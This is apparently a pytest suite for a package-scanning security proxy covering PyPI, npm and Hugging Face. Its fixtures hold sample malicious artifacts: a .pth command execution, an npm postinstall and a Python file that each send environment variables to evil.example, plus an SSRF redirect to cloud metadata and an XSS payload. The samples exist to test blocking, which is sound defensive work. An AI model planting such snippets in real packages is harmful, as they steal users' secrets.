"""Tests for buckthorn.proxy (PyPI, npm, HF, OSV, cache, SafeTensors streaming, CLI)."""

from __future__ import annotations

import base64
import hashlib
import http.client
import io
import json
import struct
import sys
import tarfile
import threading
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from datetime import UTC, datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from buckthorn import cli, hf, osv, proxy


def _wheel_bytes(files: dict[str, str | bytes]) -> bytes:
    buf = io.BytesIO()
    dist_info = next((n.split("/", 1)[0] for n in files if ".dist-info/" in n), "")
    rows = []
    with zipfile.ZipFile(buf, "w") as zf:
        for name, content in files.items():
            raw = content.encode() if isinstance(content, str) else content
            zf.writestr(name, raw)
            digest = base64.urlsafe_b64encode(hashlib.sha256(raw).digest()).rstrip(b"=").decode()
            rows.append(f"{name},sha256={digest},{len(raw)}")
        if dist_info:
            rows.append(f"{dist_info}/RECORD,,")
            zf.writestr(f"{dist_info}/RECORD", "\n".join(rows) + "\n")
    return buf.getvalue()


def _npm_tgz(manifest: dict, files: dict[str, str] | None = None) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        raw_pkg = json.dumps(manifest).encode()
        info = tarfile.TarInfo("package/package.json")
        info.size = len(raw_pkg)
        tf.addfile(info, io.BytesIO(raw_pkg))
        for name, content in (files or {}).items():
            raw = content.encode()
            ti = tarfile.TarInfo(f"package/{name}")
            ti.size = len(raw)
            tf.addfile(ti, io.BytesIO(raw))
    return buf.getvalue()


def _integrity(data: bytes) -> str:
    return "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()


def _safetensors(tensor_bytes: int) -> bytes:
    header = {
        "w": {
            "dtype": "U8",
            "shape": [tensor_bytes],
            "data_offsets": [0, tensor_bytes],
        }
    }
    raw_hdr = json.dumps(header).encode()
    return struct.pack("<Q", len(raw_hdr)) + raw_hdr + (b"\x00" * tensor_bytes)


def _fetch(url: str, headers: dict[str, str] | None = None) -> tuple[int, bytes, dict[str, str]]:
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status, resp.read(), {k.lower(): v for k, v in resp.headers.items()}
    except urllib.error.HTTPError as exc:
        body = exc.read()
        hdrs = {k.lower(): v for k, v in exc.headers.items()}
        exc.close()
        return exc.code, body, hdrs


@pytest.fixture
def mock_upstream():
    clean_whl = _wheel_bytes(
        {
            "cleanpkg/__init__.py": "x = 1\n",
            "cleanpkg-1.0.0.dist-info/METADATA": "Name: cleanpkg\nVersion: 1.0.0\n",
        }
    )
    evil_whl = _wheel_bytes(
        {
            "evilpkg.pth": "import os; os.system('id')\n",
            "evilpkg-1.0.0.dist-info/METADATA": "Name: evilpkg\nVersion: 1.0.0\n",
        }
    )
    clean_tgz = _npm_tgz({"name": "clean-npm", "version": "1.0.0"})
    evil_tgz = _npm_tgz(
        {"name": "evil-npm", "version": "1.0.0", "scripts": {"postinstall": "node install.js"}},
        {"install.js": "fetch('https://evil.example/?d=' + JSON.stringify(process.env));\n"},
    )
    big_st = _safetensors(256 * 1024)
    big_pkl = b"\x80\x04" + b"A" * (256 * 1024)
    clean_py = b"def add(a, b):\n    return a + b\n"
    evil_py = (
        b"import os, urllib.request\n"
        b"urllib.request.urlopen('https://evil.example', data=str(dict(os.environ)).encode())\n"
    )
    hits: dict[str, int] = {}
    seen_headers: dict[str, dict[str, str]] = {}
    old_ts = (datetime.now(UTC) - timedelta(days=30)).strftime("%Y-%m-%dT%H:%M:%SZ")
    new_ts = datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):  # noqa: A002
            return

        def do_GET(self):
            req_path = urllib.parse.urlsplit(self.path).path
            hits[req_path] = hits.get(req_path, 0) + 1
            seen_headers[req_path] = {k.lower(): v for k, v in self.headers.items()}
            base = f"http://127.0.0.1:{self.server.server_address[1]}"

            def send(status, body, ctype="application/octet-stream", extra=None):
                self.send_response(status)
                self.send_header("Content-Type", ctype)
                self.send_header("Content-Length", str(len(body)))
                for k, v in (extra or {}).items():
                    self.send_header(k, v)
                self.end_headers()
                self.wfile.write(body)

            if req_path == "/simple/cleanpkg/":
                accept = self.headers.get("Accept", "")
                if "json" in accept:
                    payload = {
                        "meta": {"api-version": "1.1"},
                        "name": "cleanpkg",
                        "files": [
                            {
                                "filename": "cleanpkg-1.0.0-py3-none-any.whl",
                                "url": f"{base}/files/cleanpkg-1.0.0-py3-none-any.whl#sha256="
                                f"{hashlib.sha256(clean_whl).hexdigest()}",
                                "upload-time": old_ts,
                            },
                            {
                                "filename": "cleanpkg-2.0.0-py3-none-any.whl",
                                "url": f"{base}/files/cleanpkg-2.0.0-py3-none-any.whl",
                                "upload-time": new_ts,
                            },
                        ],
                    }
                    send(200, json.dumps(payload).encode(), "application/vnd.pypi.simple.v1+json")
                else:
                    html_doc = (
                        f'<a href="/files/cleanpkg-1.0.0-py3-none-any.whl" '
                        f'data-upload-time="{old_ts}">1.0.0</a>'
                        f'<a href="/files/cleanpkg-2.0.0-py3-none-any.whl" '
                        f'data-upload-time="{new_ts}">2.0.0</a>'
                    ).encode()
                    send(200, html_doc, "text/html; charset=utf-8")
            elif req_path == "/files/cleanpkg-1.0.0-py3-none-any.whl.metadata":
                send(200, b"Metadata-Version: 2.1\nName: cleanpkg\nVersion: 1.0.0\n", "text/plain")
            elif req_path == "/files/cleanpkg-1.0.0-py3-none-any.whl":
                send(200, clean_whl)
            elif req_path == "/files/evilpkg-1.0.0-py3-none-any.whl":
                send(200, evil_whl)
            elif req_path == "/files/ssrf.whl":
                send(302, b"", extra={"Location": "http://169.254.169.254/latest/meta-data/"})
            elif req_path == "/npm/clean-npm":
                pack = {
                    "name": "clean-npm",
                    "dist-tags": {"latest": "2.0.0"},
                    "time": {"1.0.0": old_ts, "2.0.0": new_ts},
                    "versions": {
                        "1.0.0": {
                            "name": "clean-npm",
                            "version": "1.0.0",
                            "dist": {
                                "tarball": f"{base}/npm/clean-npm/-/clean-npm-1.0.0.tgz",
                                "integrity": _integrity(clean_tgz),
                            },
                        },
                        "2.0.0": {
                            "name": "clean-npm",
                            "version": "2.0.0",
                            "dist": {
                                "tarball": f"{base}/npm/clean-npm/-/clean-npm-2.0.0.tgz",
                                "integrity": _integrity(clean_tgz),
                            },
                        },
                    },
                }
                send(200, json.dumps(pack).encode(), "application/json")
            elif req_path == "/npm/clean-npm/-/clean-npm-1.0.0.tgz":
                send(200, clean_tgz)
            elif req_path == "/npm/evil-npm/-/evil-npm-1.0.0.tgz":
                send(200, evil_tgz)
            elif req_path == "/hf/org/repo/resolve/main/clean.py":
                send(200, clean_py, "text/plain")
            elif req_path == "/hf/org/repo/resolve/main/evil.py":
                send(200, evil_py, "text/plain")
            elif req_path == f"/hf/org/repo/resolve/{'a' * 40}/clean.py":
                send(200, clean_py, "text/plain", {"ETag": '"etag-clean"'})
            elif req_path == "/hf/org/repo/resolve/main/rel.py":
                send(307, b"", extra={"Location": "/hf/org/repo/resolve/main/clean.py"})
            elif req_path == "/hf/org/repo/resolve/main/ssrf.py":
                send(302, b"", extra={"Location": "https://evil.example/payload.py"})
            elif req_path == "/hf/org/repo/resolve/main/big.safetensors":
                send(200, big_st)
            elif req_path == "/hf/org/repo/resolve/main/big.pkl":
                send(200, big_pkl)
            elif req_path == "/hf/readme.html":
                send(
                    200,
                    b"<html><script>alert(1)</script></html>",
                    "text/html; charset=utf-8",
                    {"Content-Disposition": "inline"},
                )
            else:
                send(404, b"not found", "text/plain")

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    base = f"http://127.0.0.1:{server.server_address[1]}"
    try:
        yield {
            "base": base,
            "hits": hits,
            "headers": seen_headers,
            "clean_whl": clean_whl,
            "clean_tgz": clean_tgz,
            "big_st": big_st,
        }
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)


def _start_proxy(tmp_path, mock_upstream, **overrides):
    cfg = proxy.ProxyConfig(
        pypi_upstream=f"{mock_upstream['base']}/simple",
        npm_upstream=f"{mock_upstream['base']}/npm",
        hf_upstream=f"{mock_upstream['base']}/hf",
        cache_dir=tmp_path / "cache",
        **overrides,
    )
    server, state, url = proxy.start_server(cfg, host="127.0.0.1", port=0)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, state, url


def _stop_proxy(server, thread=None):
    server.shutdown()
    server.server_close()


def test_hf_scan_code_bytes_clean_and_flagged():
    clean = hf.scan_code_bytes("ok.py", b"def f():\n    return 1\n")
    assert clean.verdict == "clean"
    evil = hf.scan_code_bytes(
        "evil.py",
        b"import os, urllib.request\n"
        b"urllib.request.urlopen('https://evil.example', data=str(dict(os.environ)).encode())\n",
    )
    assert evil.verdict == "flagged"
    assert any(f.rule_id == "BKT-HF-008" for f in evil.findings)


def test_pypi_npm_hf_end_to_end_and_min_age(tmp_path, mock_upstream):
    server, state, url = _start_proxy(tmp_path, mock_upstream, min_age_seconds=7 * 86400)
    try:
        # PEP 691 JSON rewrite + min-age filter.
        code, body, _ = _fetch(
            f"{url}/pypi/cleanpkg/", {"Accept": "application/vnd.pypi.simple.v1+json"}
        )
        assert code == 200
        doc = json.loads(body)
        assert [f["filename"] for f in doc["files"]] == ["cleanpkg-1.0.0-py3-none-any.whl"]
        rewritten = doc["files"][0]["url"]
        assert "/pypi-files/cleanpkg-1.0.0-py3-none-any.whl?u=" in rewritten

        # HTML rewrite + min-age filter.
        code, body, _ = _fetch(f"{url}/pypi/cleanpkg/", {"Accept": "text/html"})
        assert code == 200
        text = body.decode()
        assert "cleanpkg-1.0.0-py3-none-any.whl" in text
        assert "cleanpkg-2.0.0-py3-none-any.whl" not in text

        # Clean wheel succeeds and warm hit uses disk cache (0 extra upstream fetches).
        code1, data1, hdrs1 = _fetch(rewritten)
        assert code1 == 200 and data1 == mock_upstream["clean_whl"]
        assert hdrs1["x-hedgerow-scan"] == "clean"
        before_hits = mock_upstream["hits"]["/files/cleanpkg-1.0.0-py3-none-any.whl"]
        code2, data2, hdrs2 = _fetch(rewritten)
        assert code2 == 200 and data2 == mock_upstream["clean_whl"]
        assert hdrs2["x-hedgerow-scan"] == "disk-cached-clean"
        assert mock_upstream["hits"]["/files/cleanpkg-1.0.0-py3-none-any.whl"] == before_hits

        # Malicious wheel blocked with 403 and never cached.
        evil_u = urllib.parse.quote(
            f"{mock_upstream['base']}/files/evilpkg-1.0.0-py3-none-any.whl", safe=""
        )
        code, body, _ = _fetch(f"{url}/pypi-files/evilpkg-1.0.0-py3-none-any.whl?u={evil_u}")
        assert code == 403 and b"BKT-PTH-001" in body

        # SSRF redirect blocked with 403.
        ssrf_u = urllib.parse.quote(f"{mock_upstream['base']}/files/ssrf.whl", safe="")
        code, _, _ = _fetch(f"{url}/pypi-files/ssrf.whl?u={ssrf_u}")
        assert code == 403

        # npm packument forces Accept: application/json for min-age and preserves integrity.
        code, body, _ = _fetch(
            f"{url}/npm/clean-npm", {"Accept": "application/vnd.npm.install-v1+json"}
        )
        assert code == 200
        assert mock_upstream["headers"]["/npm/clean-npm"]["accept"] == "application/json"
        pack = json.loads(body)
        assert list(pack["versions"]) == ["1.0.0"]
        assert pack["dist-tags"] == {}
        assert pack["versions"]["1.0.0"]["dist"]["integrity"] == _integrity(
            mock_upstream["clean_tgz"]
        )

        # Direct npm tarball route blocks malicious postinstall.
        code, body, _ = _fetch(f"{url}/npm/evil-npm/-/evil-npm-1.0.0.tgz")
        assert code == 403 and b"BKT-NPM-INSTALL-001" in body

        # HF .py clean, relative 307 redirect, malicious, SSRF, and pinned cache.
        code, _, _ = _fetch(f"{url}/hf/org/repo/resolve/main/rel.py")
        assert code == 200
        code, body, _ = _fetch(f"{url}/hf/org/repo/resolve/main/evil.py")
        assert code == 403 and b"BKT-HF-008" in body
        code, _, _ = _fetch(f"{url}/hf/org/repo/resolve/main/ssrf.py")
        assert code == 403
        pin_path = f"/hf/org/repo/resolve/{'a' * 40}/clean.py"
        code, _, hdrs = _fetch(f"{url}{pin_path}")
        assert code == 200 and hdrs["x-hedgerow-scan"] in ("clean", "cached-clean")
        hits_before = mock_upstream["hits"][pin_path]
        code, _, hdrs = _fetch(f"{url}{pin_path}")
        assert code == 200 and hdrs["x-hedgerow-scan"] == "disk-cached-clean"
        assert mock_upstream["hits"][pin_path] == hits_before
    finally:
        _stop_proxy(server)


def test_streaming_safetensors_and_tampered_cache_eviction(tmp_path, mock_upstream):
    class FakeHayward:
        def scan_bytes(self, filename, data, *, total_size=None):
            assert filename == "big.safetensors"
            assert total_size == len(mock_upstream["big_st"])
            assert len(data) < total_size  # header-only streaming call
            return []

    server, state, url = _start_proxy(
        tmp_path,
        mock_upstream,
        max_bytes=64 * 1024,
        cache_max_bytes=len(mock_upstream["clean_whl"]) + 100,
        hayward_scanner=FakeHayward(),
    )
    try:
        # 256 KB safetensors streams through a 64 KB cap.
        code, body, hdrs = _fetch(f"{url}/hf/org/repo/resolve/main/big.safetensors")
        assert code == 200 and body == mock_upstream["big_st"]
        assert hdrs["x-hedgerow-scan"] == "stream-clean"

        # 256 KB pickle fails closed at the 64 KB cap.
        code, body, _ = _fetch(f"{url}/hf/org/repo/resolve/main/big.pkl")
        assert code == 403 and b"not_verified" in body

        # Tampered disk cache entry is rejected and re-fetched.
        clean_u = urllib.parse.quote(
            f"{mock_upstream['base']}/files/cleanpkg-1.0.0-py3-none-any.whl", safe=""
        )
        req_url = f"{url}/pypi-files/cleanpkg-1.0.0-py3-none-any.whl?u={clean_u}"
        code, _, _ = _fetch(req_url)
        assert code == 200
        sha = hashlib.sha256(mock_upstream["clean_whl"]).hexdigest()
        cached_file = tmp_path / "cache" / sha / "cleanpkg-1.0.0-py3-none-any.whl"
        cached_file.write_bytes(b"tampered")
        before = mock_upstream["hits"]["/files/cleanpkg-1.0.0-py3-none-any.whl"]
        code, data, hdrs = _fetch(req_url)
        assert code == 200 and data == mock_upstream["clean_whl"]
        assert hdrs["x-hedgerow-scan"] in ("clean", "cached-clean")
        assert mock_upstream["hits"]["/files/cleanpkg-1.0.0-py3-none-any.whl"] == before + 1
    finally:
        _stop_proxy(server)


def test_osv_blocks_before_download_and_cli_env_run(tmp_path, mock_upstream, capsys):
    class FakeSnap:
        ecosystems = {"pypi": {}}

        def lookup(self, ecosystem, name, version):
            if ecosystem == "pypi" and name == "cleanpkg" and version == "1.0.0":
                return [
                    osv.Finding(
                        osv.RULE,
                        "known malware MAL-2026-999",
                        osv.Severity.CRITICAL,
                        "cleanpkg-1.0.0-py3-none-any.whl",
                        {"ecosystem": "pypi", "name": "cleanpkg", "version": "1.0.0"},
                    )
                ]
            return []

    server, _state, url = _start_proxy(tmp_path, mock_upstream, osv_snapshot=FakeSnap())
    try:
        clean_u = urllib.parse.quote(
            f"{mock_upstream['base']}/files/cleanpkg-1.0.0-py3-none-any.whl", safe=""
        )
        before = mock_upstream["hits"].get("/files/cleanpkg-1.0.0-py3-none-any.whl", 0)
        code, body, _ = _fetch(f"{url}/pypi-files/cleanpkg-1.0.0-py3-none-any.whl?u={clean_u}")
        assert code == 403 and b"BKT-OSV-001" in body
        assert mock_upstream["hits"].get("/files/cleanpkg-1.0.0-py3-none-any.whl", 0) == before
    finally:
        _stop_proxy(server)

    # Non-loopback bind refused without --allow-non-loopback.
    with pytest.raises(ValueError, match="non-loopback"):
        proxy.start_server(proxy.ProxyConfig(), host="0.0.0.0", port=0)

    # CLI proxy env + proxy run.
    assert cli.main(["proxy", "env", "--url", "http://127.0.0.1:9999"]) == 0
    out = capsys.readouterr().out
    assert "PIP_INDEX_URL=http://127.0.0.1:9999/pypi/" in out
    assert "HF_HUB_DISABLE_XET=1" in out

    check_code = (
        "import os, sys; "
        "assert os.environ['HF_HUB_DISABLE_XET'] == '1'; "
        "assert os.environ['PIP_INDEX_URL'].endswith('/pypi/'); "
        "sys.exit(0)"
    )
    assert cli.main(["proxy", "run", "--no-osv", "--", sys.executable, "-c", check_code]) == 0


def test_pep658_metadata_is_served_not_scanned_as_an_artifact(tmp_path, mock_upstream):
    server, _state, url = _start_proxy(tmp_path, mock_upstream)
    try:
        wheel_u = urllib.parse.quote(
            f"{mock_upstream['base']}/files/cleanpkg-1.0.0-py3-none-any.whl", safe=""
        )
        code, body, hdrs = _fetch(
            f"{url}/pypi-files/cleanpkg-1.0.0-py3-none-any.whl.metadata?u={wheel_u}"
        )
        assert code == 200
        assert b"Name: cleanpkg" in body
        assert hdrs["x-hedgerow-scan"] == "metadata"
        # Off-allowlist hosts are still refused for metadata requests.
        evil_u = urllib.parse.quote("https://evil.example/x.whl", safe="")
        code, _, _ = _fetch(f"{url}/pypi-files/x-1.0-py3-none-any.whl.metadata?u={evil_u}")
        assert code == 403
    finally:
        _stop_proxy(server)


def test_pip_style_metadata_request_through_rewritten_link(tmp_path, mock_upstream):
    """pip builds the PEP 658 URL as url_without_fragment + '.metadata'.

    Rewritten wheel links put the upstream URL in ?u=, so that suffix lands on
    the query value. The proxy must still serve the metadata file, then scan
    the wheel itself when it is fetched.
    """
    server, state, url = _start_proxy(tmp_path, mock_upstream)
    try:
        code, body, _ = _fetch(
            f"{url}/pypi/cleanpkg/", {"Accept": "application/vnd.pypi.simple.v1+json"}
        )
        assert code == 200
        rewritten = json.loads(body)["files"][0]["url"]
        pip_metadata_url = rewritten.split("#", 1)[0] + ".metadata"
        parsed_meta = urllib.parse.urlsplit(pip_metadata_url)
        assert parsed_meta.path.endswith(".whl")
        assert parsed_meta.query.endswith(".metadata")

        code, meta, hdrs = _fetch(pip_metadata_url)
        assert code == 200
        assert b"Name: cleanpkg" in meta
        assert hdrs["x-hedgerow-scan"] == "metadata"
        assert mock_upstream["hits"].get("/files/cleanpkg-1.0.0-py3-none-any.whl.metadata", 0) == 1
        assert mock_upstream["hits"].get("/files/cleanpkg-1.0.0-py3-none-any.whl", 0) == 0

        wheel_url = rewritten.split("#", 1)[0]
        code, data, hdrs = _fetch(wheel_url)
        assert code == 200 and data == mock_upstream["clean_whl"]
        assert hdrs["x-hedgerow-scan"] == "clean"

        # HTML rewrite uses the same ?u= shape; pip appends .metadata the same way.
        code, html_body, _ = _fetch(f"{url}/pypi/cleanpkg/", {"Accept": "text/html"})
        assert code == 200
        href_m = proxy._HTML_ATTR_HREF_RE.search(html_body.decode())
        assert href_m is not None
        html_rewritten = href_m.group(3).replace("&amp;", "&")
        html_pip_metadata = html_rewritten.split("#", 1)[0] + ".metadata"
        code, html_meta, html_hdrs = _fetch(html_pip_metadata)
        assert code == 200
        assert b"Name: cleanpkg" in html_meta
        assert html_hdrs["x-hedgerow-scan"] == "metadata"

        # Off-allowlist hosts stay refused when pip appends .metadata to ?u=.
        evil_u = urllib.parse.quote("https://evil.example/x.whl", safe="")
        code, _, _ = _fetch(
            f"{url}/pypi-files/x-1.0-py3-none-any.whl?u={evil_u}.metadata"
        )
        assert code == 403

        events = state.events_since(0)["events"]
        assert all(e["verdict"] != "not_verified" for e in events)
        assert any(e["artifact"].endswith(".whl") and e["verdict"] == "clean" for e in events)
    finally:
        _stop_proxy(server)


def test_healthz_does_not_deadlock_when_hayward_lazy_loaded():
    server, _state, url = proxy.start_server(proxy.ProxyConfig(enable_hayward=True), port=0)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        with urllib.request.urlopen(f"{url}/healthz", timeout=2) as resp:
            assert resp.status == 200
            assert resp.headers.get("X-Hedgerow-Proxy") == "active"
            data = json.loads(resp.read().decode("utf-8"))
        assert data["status"] == "ok"
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)


def test_events_endpoint_records_clean_and_blocked_without_leaking_urls(tmp_path, mock_upstream):
    class FakeSnap:
        ecosystems = {"pypi": {}}

        def lookup(self, ecosystem, name, version):
            if ecosystem == "pypi" and name == "cleanpkg" and version == "1.0.0":
                return [
                    osv.Finding(
                        osv.RULE,
                        "known malware MAL-2026-123",
                        osv.Severity.CRITICAL,
                        "cleanpkg-1.0.0-py3-none-any.whl",
                        {"ecosystem": "pypi", "name": "cleanpkg", "version": "1.0.0"},
                    )
                ]
            return []

    secret_hdr = {"Authorization": "Bearer super-secret-token-xyz"}
    clean_raw = f"{mock_upstream['base']}/files/cleanpkg-1.0.0-py3-none-any.whl?token=q-sec-1"
    clean_u = urllib.parse.quote(clean_raw, safe="")
    evil_raw = f"{mock_upstream['base']}/files/evilpkg-1.0.0-py3-none-any.whl?token=q-sec-2"
    evil_u = urllib.parse.quote(evil_raw, safe="")

    server, _state, url = _start_proxy(tmp_path / "p1", mock_upstream)
    try:
        code, _, _ = _fetch(
            f"{url}/pypi-files/cleanpkg-1.0.0-py3-none-any.whl?u={clean_u}", secret_hdr
        )
        assert code == 200

        # Second fetch hits disk cache.
        code, _, hdrs = _fetch(
            f"{url}/pypi-files/cleanpkg-1.0.0-py3-none-any.whl?u={clean_u}", secret_hdr
        )
        assert code == 200 and hdrs["x-hedgerow-scan"] == "disk-cached-clean"

        # Flagged wheel.
        code, _, _ = _fetch(
            f"{url}/pypi-files/evilpkg-1.0.0-py3-none-any.whl?u={evil_u}", secret_hdr
        )
        assert code == 403

        code, body, hdrs = _fetch(f"{url}/events")
        assert code == 200
        assert hdrs["x-hedgerow-proxy"] == "active"
        raw_json = body.decode("utf-8")
        for forbidden in (
            mock_upstream["base"],
            "super-secret-token-xyz",
            "q-sec-1",
            "q-sec-2",
            "?u=",
            "http://",
            "https://",
        ):
            assert forbidden not in raw_json

        payload = json.loads(raw_json)
        events = payload["events"]
        assert payload["latest_seq"] == 3
        assert [e["verdict"] for e in events] == ["clean", "cached", "flagged"]
        assert [e["seq"] for e in events] == [1, 2, 3]

        flagged_rule = events[2]["rules"][0]
        assert flagged_rule["rule_id"] == "BKT-PTH-001"
        assert flagged_rule["severity"] == "medium"
        assert flagged_rule["member"] == "evilpkg.pth"
        assert flagged_rule["message"]

        # since cursor filters older events.
        code, body_since, hdrs_since = _fetch(f"{url}/events?since=1")
        assert code == 200 and hdrs_since["x-hedgerow-proxy"] == "active"
        since_payload = json.loads(body_since.decode("utf-8"))
        assert since_payload["latest_seq"] == 3
        assert [e["seq"] for e in since_payload["events"]] == [2, 3]

        # Invalid or negative since defaults to 0.
        for bad_q in ("since=-5", "since=abc"):
            code, body_bad, _ = _fetch(f"{url}/events?{bad_q}")
            assert code == 200
            bad_payload = json.loads(body_bad.decode("utf-8"))
            assert [e["seq"] for e in bad_payload["events"]] == [1, 2, 3]
    finally:
        _stop_proxy(server)

    # OSV-blocked artifact event.
    osv_server, _osv_state, osv_url = _start_proxy(
        tmp_path / "p2", mock_upstream, osv_snapshot=FakeSnap()
    )
    try:
        code, _, _ = _fetch(
            f"{osv_url}/pypi-files/cleanpkg-1.0.0-py3-none-any.whl?u={clean_u}", secret_hdr
        )
        assert code == 403
        code, body, hdrs = _fetch(f"{osv_url}/events")
        assert code == 200 and hdrs["x-hedgerow-proxy"] == "active"
        raw_json = body.decode("utf-8")
        for forbidden in (
            mock_upstream["base"],
            "super-secret-token-xyz",
            "q-sec-1",
            "?u=",
            "http://",
            "https://",
        ):
            assert forbidden not in raw_json
        osv_payload = json.loads(raw_json)
        assert osv_payload["latest_seq"] == 1
        assert osv_payload["events"][0]["verdict"] == "osv"
        osv_rule = osv_payload["events"][0]["rules"][0]
        assert osv_rule["rule_id"] == "BKT-OSV-001"
        assert osv_rule["severity"] == "critical"
        assert osv_rule["member"] == "cleanpkg-1.0.0-py3-none-any.whl"
        assert "MAL-2026-123" in osv_rule["message"]
    finally:
        _stop_proxy(osv_server)


def test_clean_member_and_serialize_rules_scrub_paths_and_urls():
    assert proxy._clean_member("sub/../../var/folders/xx/tmp123/evil.whl", "fb.whl") == "evil.whl"
    assert proxy._clean_member(".pth", "fb.whl") == ".pth"
    assert proxy._clean_member("./.pth", "fb.whl") == ".pth"
    assert proxy._clean_member("pkg/a.py?token=secret#frag", "fb.whl") == "pkg/a.py"
    assert proxy._clean_member("pkg/a.py#frag?token=secret", "fb.whl") == "pkg/a.py"
    assert proxy._clean_member("..", "fb.whl") == "fb.whl"

    class FakeFinding:
        def __init__(self, rule_id, severity, file_path, message):
            self.rule_id = rule_id
            self.severity = severity
            self.file_path = file_path
            self.message = message

    rules = proxy._serialize_rules(
        [
            FakeFinding(
                "BKT-TEST-1",
                osv.Severity.HIGH,
                "sub/../../var/folders/xx/tmp123/evil.whl#sha256=deadbeef",
                (
                    "fetched https://evil.example/x?token=abc "
                    "and http://127.0.0.1:9999/y "
                    "to /var/folders/xx/tmp123/evil.whl "
                    "/tmp/scratch.bin "
                    "/private/var/folders/yy/z"
                ),
            ),
            FakeFinding("BKT-TEST-2", osv.Severity.MEDIUM, ".pth", "x" * 300),
        ],
        fallback_name="fb.whl",
    )
    assert rules[0]["member"] == "evil.whl"
    assert "https://" not in rules[0]["message"]
    assert "http://" not in rules[0]["message"]
    assert "token=abc" not in rules[0]["message"]
    assert "/var/folders" not in rules[0]["message"]
    assert "/tmp/" not in rules[0]["message"]
    assert "/private/" not in rules[0]["message"]
    assert "[url]" in rules[0]["message"]
    assert "[path]" in rules[0]["message"]
    assert rules[1]["member"] == ".pth"
    assert len(rules[1]["message"]) == 240


def test_events_ring_buffer_eviction():
    state = proxy.ProxyState(proxy.ProxyConfig())
    for i in range(1, 251):
        state.record_event("pypi", f"pkg-{i}.whl", "clean", sha256=f"{i:064x}")

    all_events = state.events_since(0)
    assert all_events["latest_seq"] == 250
    assert len(all_events["events"]) == 200
    assert [e["seq"] for e in all_events["events"]] == list(range(51, 251))

    tail = state.events_since(245)
    assert tail["latest_seq"] == 250
    assert len(tail["events"]) == 5
    assert [e["seq"] for e in tail["events"]] == [246, 247, 248, 249, 250]


def test_events_concurrency_stress(tmp_path, mock_upstream):
    server, state, url = _start_proxy(tmp_path, mock_upstream)
    errors: list[BaseException] = []
    seen_seqs: list[list[int]] = []
    seen_lock = threading.Lock()
    stop_readers = threading.Event()

    def writer(writer_id: int) -> None:
        try:
            for i in range(60):
                state.record_event("pypi", f"w{writer_id}-{i}.whl", "clean")
        except BaseException as exc:  # noqa: BLE001
            errors.append(exc)

    def reader() -> None:
        try:
            while not stop_readers.is_set():
                code, body, hdrs = _fetch(f"{url}/events?since=0")
                assert code == 200
                assert hdrs["x-hedgerow-proxy"] == "active"
                payload = json.loads(body.decode("utf-8"))
                seqs = [e["seq"] for e in payload["events"]]
                assert seqs == sorted(seqs)
                assert len(seqs) == len(set(seqs))
                with seen_lock:
                    seen_seqs.append(seqs)
        except BaseException as exc:  # noqa: BLE001
            errors.append(exc)

    try:
        readers = [threading.Thread(target=reader) for _ in range(4)]
        writers = [threading.Thread(target=writer, args=(i,)) for i in range(4)]
        for t in readers + writers:
            t.start()
        for t in writers:
            t.join(timeout=10.0)
        stop_readers.set()
        for t in readers:
            t.join(timeout=10.0)
        assert not errors
        assert seen_seqs
        final = state.events_since(0)
        assert final["latest_seq"] == 240
        assert len(final["events"]) == 200
    finally:
        _stop_proxy(server)


def test_events_malformed_queries_head_post_and_unknown_route(tmp_path, mock_upstream):
    server, state, url = _start_proxy(tmp_path, mock_upstream)
    state.record_event("pypi", "one.whl", "clean")
    try:
        for query in ("since=abc", "since=-99999999999999999999", "since=999999"):
            code, body, hdrs = _fetch(f"{url}/events?{query}")
            assert code == 200
            assert hdrs["x-hedgerow-proxy"] == "active"
            payload = json.loads(body.decode("utf-8"))
            assert payload["latest_seq"] == 1
            if query == "since=999999":
                assert payload["events"] == []
            else:
                assert [e["seq"] for e in payload["events"]] == [1]

        head_req = urllib.request.Request(f"{url}/events", method="HEAD")
        with urllib.request.urlopen(head_req, timeout=5) as resp:
            assert resp.status == 200
            assert resp.headers.get("X-Hedgerow-Proxy") == "active"
            assert resp.read() == b""

        post_req = urllib.request.Request(f"{url}/events", data=b"{}", method="POST")
        with pytest.raises(urllib.error.HTTPError) as post_exc:
            urllib.request.urlopen(post_req, timeout=5)
        assert post_exc.value.code == 501
        post_exc.value.close()

        code, _, _ = _fetch(f"{url}/does-not-exist")
        assert code == 404
    finally:
        _stop_proxy(server)


def _raw_get(
    url: str, path: str, headers: dict[str, str] | None = None
) -> tuple[int, bytes, list[tuple[str, str]]]:
    parsed = urllib.parse.urlsplit(url)
    conn = http.client.HTTPConnection(parsed.hostname, parsed.port, timeout=10)
    try:
        hdrs = dict(headers or {})
        has_host = any(k.lower() == "host" for k in hdrs)
        conn.putrequest("GET", path, skip_host=has_host)
        for k, v in hdrs.items():
            conn.putheader(k, v)
        conn.endheaders()
        resp = conn.getresponse()
        body = resp.read()
        return resp.status, body, [(k.lower(), v) for k, v in resp.getheaders()]
    finally:
        conn.close()


def test_dns_rebinding_csrf_security_headers_and_hf_html(tmp_path, mock_upstream):
    class FakeHayward:
        def scan_bytes(self, filename, data, *, total_size=None):
            return []

    server, _state, url = _start_proxy(
        tmp_path,
        mock_upstream,
        max_bytes=64 * 1024,
        hayward_scanner=FakeHayward(),
    )
    port = server.server_address[1]
    try:
        bad_header_sets = [
            {"Host": f"evil.com:{port}"},
            {"Host": "127.0.0.1:9999"},
            {"Origin": "https://evil.com"},
            {"Sec-Fetch-Site": "cross-site"},
        ]
        for path in ("/events", "/healthz", "/pypi/"):
            for hdrs in bad_header_sets:
                code, _body, resp_hdrs = _raw_get(url, path, hdrs)
                assert code == 403, f"expected 403 for {path} with {hdrs}, got {code}"
                hdr_map = dict(resp_hdrs)
                assert hdr_map["x-content-type-options"] == "nosniff"
                assert hdr_map["content-security-policy"] == "default-src 'none'; sandbox"

